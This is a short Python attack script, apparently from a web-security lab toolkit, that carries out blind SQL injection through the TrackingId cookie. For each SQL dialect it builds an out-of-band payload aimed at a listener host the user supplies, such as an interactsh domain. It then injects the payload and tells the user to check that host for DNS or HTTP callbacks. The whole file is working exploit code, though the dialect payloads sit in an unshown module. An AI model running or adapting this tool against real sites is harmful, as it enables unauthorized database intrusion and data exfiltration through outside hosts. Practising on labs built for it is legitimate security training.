#!/usr/bin/env python3
from urllib.parse import quote

from lib.client import Target, base_parser
from lib.sqli import dialects


def main() -> None:
    ap = base_parser()
    ap.add_argument("listener", help="OOB listener hostname (e.g. interactsh domain)")
    args = ap.parse_args()

    with Target.from_url(args.url, session=args.session, http2=False) as target:
        tracking = target.grab_cookie("TrackingId") or "x"
        fired = []
        for dialect in dialects.CANDIDATES:
            suffix = dialect.oob(args.listener)
            if suffix is None:
                continue
            payload = quote(f"{tracking}' {suffix}", safe="")
            target.get("/", inject={"TrackingId": payload})
            fired.append(dialect.name)

    print("fired OOB payload for:", ", ".join(fired) or "(none)")
    print(f"check {args.listener} for a DNS/HTTP interaction")


if __name__ == "__main__":
    main()
